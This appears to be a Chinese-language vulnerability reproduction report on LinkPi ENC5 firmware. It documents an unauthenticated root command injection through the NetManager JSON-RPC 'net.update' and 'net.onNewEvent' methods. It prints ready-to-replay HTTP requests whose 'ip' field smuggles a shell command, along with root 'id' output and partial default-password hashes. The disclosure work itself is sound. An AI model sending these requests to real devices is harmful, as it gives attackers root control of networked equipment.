# VULN-netmanager-rpc-cmd-injection —— LinkPi ENC5 20260930 nginx `/RPC2` 反代未认证命令注入（NetManager JSON-RPC `dhcpDone` → `system("echo … > /etc/hostname")`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（nginx `web.conf` 的 `/RPC2` 反代 + vendor `/link/bin/NetManager`）
- 漏洞组件：`/link/bin/NetManager`（Qt JSON-RPC daemon，`JsonRPCServer`，object `net`，
  监听 `127.0.0.1:6002`），经 nginx `web.conf` 第 25–28 行
  `location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }` 暴露在 **80 端口**，无任何认证。
- 根因（两条 vendor 代码路径的组合）：
  1. `Worker::update(QString json)`（`/link/bin/NetManager` 0x1a824，JSON-RPC 方法 `net.update`）
     把请求里的 JSON 解码成 `QVariantMap` 后写入 `Worker+0x14`（`m_state`）并调用
     `LinkObject::setData()`（同时原样写 `/link/config/netManager.json`）。
     **`net.update` 不做任何认证，也不校验 map 的形状。**
  2. `Worker::onNewEvent(QString type, QVariant)`（0x17fac，JSON-RPC 方法
     `net.onNewEvent`，槽）在 `type == "dhcpDone"` 时调用 `LinkObject::invoke("getState")`，
     然后读 `m_state["interface"][ m_state["gw"].toString() ]["ip"].toString()`
     拼出字符串
     `"echo " + <ip> + " > /etc/hostname"`
     （`"echo "` @0x18c18、`" > /etc/hostname"` @0x18c74），在 0x18d1c 调 **`system()`**，
     紧接着 0x18d48 调 `system("hostname -F /etc/hostname")`。
     `<ip>` 未加引号，直接进 shell。
  - `m_state` 完全由 `net.update` 的请求 JSON 控制 → `ip` 字段 = 任意 shell 命令；
    NetManager 以 root 运行 → 未认证 root 命令执行。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `POST /RPC2` JSON-RPC `net.update`，params[0] 为 JSON 字符串
     `{"gw":"<key>","interface":{"<key>":{"ip":"A; id > /link/config/<probe>.txt; #"}}}`
  2. `POST /RPC2` JSON-RPC `net.onNewEvent`，params `["dhcpDone","x"]`
  - shell 实际执行：`echo A; id > /link/config/<probe>.txt; # > /etc/hostname`
- 可观察现象：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`（Web UI 有 `session.php` 会话门）
  - 对照 2：触发前 `GET /config/<probe>.txt` → 404
  - 触发：`net.update` → `{"result": true}`；`net.onNewEvent` → `{"result": null}`
  - 读回：`GET /config/<probe>.txt` → `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：注入命令写 `/proc/net/tcp` 到 `/link/config/<src>`，读回显示
    `172.17.0.5:80 <- 192.168.65.1:<port> ESTABLISHED`（非回环的 Docker 转发客户端地址）
- 证据：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`（见 §5）、
  `poc/VULN-netmanager-rpc-cmd-injection.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 前置条件：
  - **NetManager 必须处于运行状态**。真实固件启动脚本 `/link/shell/init.sh` 第 16 行
    无条件执行 `/link/bin/NetManager &`，`/link/shell/app.sh` 的 `default_programs` 也包含
    `/link/bin/NetManager`（守护拉起）；即出厂设备默认运行该 daemon。
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx，见本报告 §3）
    没有自动拉起该 daemon，因此**在实验容器内按固件启动方式手工启动它**（不改镜像、不加
    特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc5_20260930 sh -c \
      'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
    ```
    之后 nginx 的 `/RPC2`（80 端口）即把请求反代到 `127.0.0.1:6002`。
- 不需要的条件：无需会话、无需 Digest、无需任何 header/凭据；不需要设备重启。
- 不覆盖的路径：
  - 未启动的其它 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、
    `/RPC5`→7010 PTZ、`/RPC6`→7020（ENC5 无 Monitor 二进制，无后端）、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、
    `/RPC9`→7050）见 §7。
  - NetManager 其它方法（`net.getState` / `net.scanWifi` / `net.setSimpleWifi` / `net.update`
    的任意落盘）未发现同等命令执行影响，列为候选（§7）。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57359）；nginx/1.22.1、PHP/8.0.28
- 本轮改动：**仅实验容器内**启动 vendor `/link/bin/NetManager`（见 §2），镜像未改；
  容器内 `/link/config/netManager.json` 会被 `net.update` 重写（这是漏洞自身的效果）。
- 容器内观察到的副作用（如实记录）：
  - `net.getState()`（`{gw, interface}`）在 `net.update` 之后不是同步刷新（经 LinkObject
    排队处理），PoC 用有界轮询等 `result["gw"] == <key>` 再发 `net.onNewEvent`。
  - 若 state 的 `interface` 里写了真实网卡名（如 `eth0`），`dhcpDone` 分支还会对每个接口
    执行 `ip addr del <ip>/32 dev eth0` / `ip rule add from <ip> table 2`，随后 NetManager 在 qemu 下 SIGSEGV（`ip: can't talk to rtnetlink` 之后）。
    PoC 用不存在的网卡名 `nmk_<hex>` 作为 `gw`/`interface` 键，避开网卡重配路径，
    命令执行点不受影响，daemon 也不会退出。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 <image>
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh 的方式启动 vendor NetManager（镜像 entry.sh 不启动它）
docker exec -d linkpi_enc5_20260930 sh -c \
  'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等到 127.0.0.1:6002 在容器内 listen：
docker exec linkpi_enc5_20260930 sh -c 'grep -q ":1772 " /proc/net/tcp && echo LISTEN'
bash $KIT/scripts/repro-verify.sh poc/VULN-netmanager-rpc-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-netmanager-rpc-cmd-injection \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `probe`/`srcprobe`/`gw` 名，全部带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/nm_<8hex>.txt` | 404（对照） |
| 3 | `POST /RPC2` `net.update`（params = 含注入命令的 state JSON） | 200 `{"result":true}` |
| 4 | `POST /RPC2` `net.getState`（轮询，最多 6s） | `result.gw == nmk_<hex>` |
| 5 | `POST /RPC2` `net.onNewEvent` `["dhcpDone","x"]` | 200 `{"result":null}` |
| 6 | `GET /config/nm_<8hex>.txt` | 200 `uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 7 | 同 3–5，但 command 改为 `cat /proc/net/tcp > /link/config/nm_src_<hex>.txt`，再 GET | 200，`ESTABLISHED` 对端 `192.168.65.1` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c13c298446ff726a8b51642c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=61b2fbdf206e1e59c77883e1b9851c02; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/nm_<hex>.txt` → 404

```http
GET /config/nm_b78d9f1a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c13c298446ff726a8b51642c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发 A：未认证 `POST /RPC2` `net.update`，state JSON 的 `interface.*.ip` 拼 `; id > /link/config/nm_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 179
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c13c298446ff726a8b51642c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"nmk_243f6d\", \"interface\": {\"nmk_243f6d\": {\"ip\": \"A; id > /link/config/nm_b78d9f1a.txt; #\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 4 步：触发 B：`POST /RPC2` `net.onNewEvent`（`["dhcpDone", "x"]`）→ NetManager 对事件参数 `system()`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 84
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c13c298446ff726a8b51642c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.onNewEvent", "params": ["dhcpDone", "x"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 5 步：读回：`GET /config/nm_<hex>.txt` → `uid=0(root)`

```http
GET /config/nm_b78d9f1a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c13c298446ff726a8b51642c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/nm_src_<hex>.txt`

```http
GET /config/nm_src_c1474fe5.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c13c298446ff726a8b51642c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 0B0011AC:0050 0141A8C0:90D5 01 00000000:00000000 00:00000000 00000000     0        0 453421598 1 000000002d7a8b23 20 4 30 10 -1
  36: 0100007F:8F00 0100007F:1772 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`
- 帧数：**370**；sha256：`05dbc9dac66891ee29ada19f6dc01814270cf4f3079a67d79a756b0d7f18d5bf`
- 本次运行 nonce：`RV-c13c298446ff726a8b51642c`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **27** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57359`（宿主发布端口）；时间窗 2026-12-20T02:15:10Z – 2026-12-20T02:15:12Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：27 个 HTTP 请求、27 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /config/nm_b78d9f1a.txt` → 帧 19 (**404**)
  - 帧 30 `POST /RPC2` → 帧 33 (**200**)
  - 帧 44 `POST /RPC2` → 帧 47 (**200**)
  - 帧 58 `POST /RPC2` → 帧 61 (**200**)
  - 帧 72 `POST /RPC2` → 帧 75 (**200**)
  - 帧 86 `POST /RPC2` → 帧 89 (**200**)
  - 帧 101 `POST /RPC2` → 帧 103 (**200**)
  - 帧 114 `POST /RPC2` → 帧 117 (**200**)
  - 帧 128 `POST /RPC2` → 帧 131 (**200**)
  - 帧 142 `POST /RPC2` → 帧 145 (**200**)
  - 帧 156 `POST /RPC2` → 帧 159 (**200**)
  - 帧 171 `POST /RPC2` → 帧 173 (**200**)
  - 帧 184 `POST /RPC2` → 帧 187 (**200**)
  - 帧 198 `POST /RPC2` → 帧 201 (**200**)
  - 帧 212 `POST /RPC2` → 帧 215 (**200**)
  - 帧 226 `POST /RPC2` → 帧 229 (**200**)
  - 帧 240 `POST /RPC2` → 帧 243 (**200**)
  - 帧 254 `POST /RPC2` → 帧 257 (**200**)
  - 帧 268 `POST /RPC2` → 帧 271 (**200**)
  - 帧 282 `POST /RPC2` → 帧 285 (**200**)
  - 帧 296 `POST /RPC2` → 帧 299 (**200**)
  - 帧 309 `GET /config/nm_b78d9f1a.txt` → 帧 311 (**200**)
  - 帧 322 `POST /RPC2` → 帧 325 (**200**)
  - 帧 337 `POST /RPC2` → 帧 339 (**200**)
  - 帧 350 `POST /RPC2` → 帧 353 (**200**)
  - 帧 363 `GET /config/nm_src_c1474fe5.txt` → 帧 365 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 33（stream 2）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": true }`
- 帧 47（stream 3）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 61（stream 4）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 75（stream 5）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 89（stream 6）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 103（stream 7）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 117（stream 8）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 131（stream 9）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 145（stream 10）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 159（stream 11）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 173（stream 12）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 187（stream 13）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/nm_b78d9f1a.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 A | `POST /RPC2 net.update`（未认证 state JSON） | 200 `result=true` | 200 `true` |
| 同步 | `net.getState` 轮询 | `result.gw == <key>` | 命中 |
| 触发 B | `POST /RPC2 net.onNewEvent ["dhcpDone","x"]` | 200 `result=null` | 200 `null` |
| 读回 | `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入写 `/proc/net/tcp` 后读回 | 非回环 ESTABLISHED 客户端 | `192.168.65.1` |

## 7. 本轮其他已测候选（未出条目，如实记录）

- 非 PHP 面 / nginx 反代后端（本轮主题）：
  - **NetManager**（6002，`/RPC2`）：除本条外，`net.onNewEvent` 的第二个参数是 `QVariant`，
    经 JSON-RPC `JsonRPCServer::convertArgs` 的 `QString→QVariant` 转换可以调用（本条用到）；
    JSON 对象 map 直接作为 `QVariant` 参数时 `convertArgs` 会按 `QVariant::nameToType("QVariant")`
    比较失败、把变体原样传入，出现 Qt 警告 `Trying to construct an instance of an invalid type`，
    不能把 map 直接送进槽（非必要——`net.update` 已能把 state 写进 `m_state`）。
    `net.setSimpleWifi(ssid, passwd)`、`net.scanWifi`、`net.getState` 未发现 exec/文件写。
  - **Encoder**（6001，`/RPC`）：`Link::init` → `AntiCopy()`（libLinkBase 0x1e534）读
    `/link/config/board.json` 的 `interfaceV`/`interfaceA`；缺项走 `McuCheck::check()`
    （串口 MCU）5 次失败后 `QCoreApplication::quit`，`Link::init` `qFatal("init error")`。
    实测把容器内 `board.json` 改成 `{"interfaceV":{},"interfaceA":{}}` 可绕过 `init error`
    （随后又需 `QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms`、`QT_QPA_PLATFORM=offscreen`
    才过 Qt 平台插件），但随后卡在 HiSilicon MPP：`open sys: No such file or directory` /
    `HI_MPI_SYS_Exit failed 0x2` / `init system failed` → 容器无内核 MPP 驱动，**硬件依赖，
    无法在容器内起**。Encoder 的 `Config::loadConfig` 确有 `system("cp ... ...bak")` 拼接和
    若干 RPC 方法，留作候选。
  - **PortCtrl**（6003，`/RPC3`）：`Worker::loadConfig` 里 `system("iptables -F -t nat")`、
    `system(sprintf("iptables -t nat -A PREROUTING -p tcp --dport %d -j DNAT --to :%d", ...))`
    端口用 `toInt()`，无注入；容器内 iptables 失败（无 netfilter）后进程段错误。
    另 `port.update(json)` 仅写配置。
  - **mqtt**（6004，`/RPC4`）：容器内一启动即段错误（`qemu uncaught signal 11`），未起。
  - **PTZ**（7010，`/RPC5`）：未认证可达（`ptz.script` 返回 `{"code":0,"msg":"执行成功"}`）；
    `ptz.onCheckOnvifDevice(ip,user,pass)`/`onGetOnvifDevices` 会对给定 IP 发 ONVIF SOAP
    （SSRF 候选，未形成 ≥7.0 影响证据，未实测外发确认）。无 `system`/`/bin/sh` 引用。
  - **Monitor**（7020，`/RPC6`）：ENC5 **无** `/link/bin/Monitor` 二进制（ENCSH 才有），`/RPC6` 无后端；
    ENCSH 上实测的 `gpio.update(json)` / `remote.onEvent` 等不适用于 ENC5，本轮 ENC5 未测。
  - **OLED**（7030，`/RPC7`）：未认证可达（`oled.getOledType` → `{"height":64,"type":"ZJY64128","width":120}`）；
    `onReceiveNotify(msg, keepTime)` 纯显示，无 exec/文件。
  - **Logger**（7040，`/RPC8`）：`VirtualTerminal::redirect` 要 `TIOCCONS`，容器内无
    `CAP_SYS_ADMIN` 时 `exit(1)`（`/tmp` 日志），进程起不来；未实测 RPC 面（仅 `getLogs/clearLogs`）。
  - **websocket** `/socket.io`（7857）与 `/logger.io`（7859，Logger）：
    后端未监听（Remote/Logger 未起）；`/webrtc`（8081）后端 `rtc` 未起；
    `rtmp` 1935 / `8888` / `8801` / `8802` / `88` 未在镜像中启动。
  - **onvif**（`/link/bin/onvif/*`）、`tailscaled`、`frpc`、`rtty`、`Scriptor` 等：未启动；
    其中 onvif 需 `eth` 参数与 `service.json onvif=true` 的 init 流程，未实测。

## 8. 参考

- 固件 `/link/bin/NetManager`（0x17fac `Worker::onNewEvent`、0x1a824 `Worker::update`、
  0x18c18/0x18c74/0x18d1c/0x18d48 的 `echo `/` > /etc/hostname`/`system`），
  `/usr/lib/libLinkBase.so.1.0.0`（`JsonRPCServer`、`LinkObject::invoke/setData`），
  `/usr/nginx/conf/web.conf` 第 25–28 行（`/RPC2` → `127.0.0.1:6002/RPC`），
  `/link/shell/init.sh` 第 16 行（`/link/bin/NetManager &`）
- 本报告 §3（镜像/固件环境）、`REPORT-VULN-uploadpatch-tar-symlink-rce.md` §7
  （上轮把 `/RPC*` 记为「容器内无后端监听」的候选，本条为对该候选的实测）
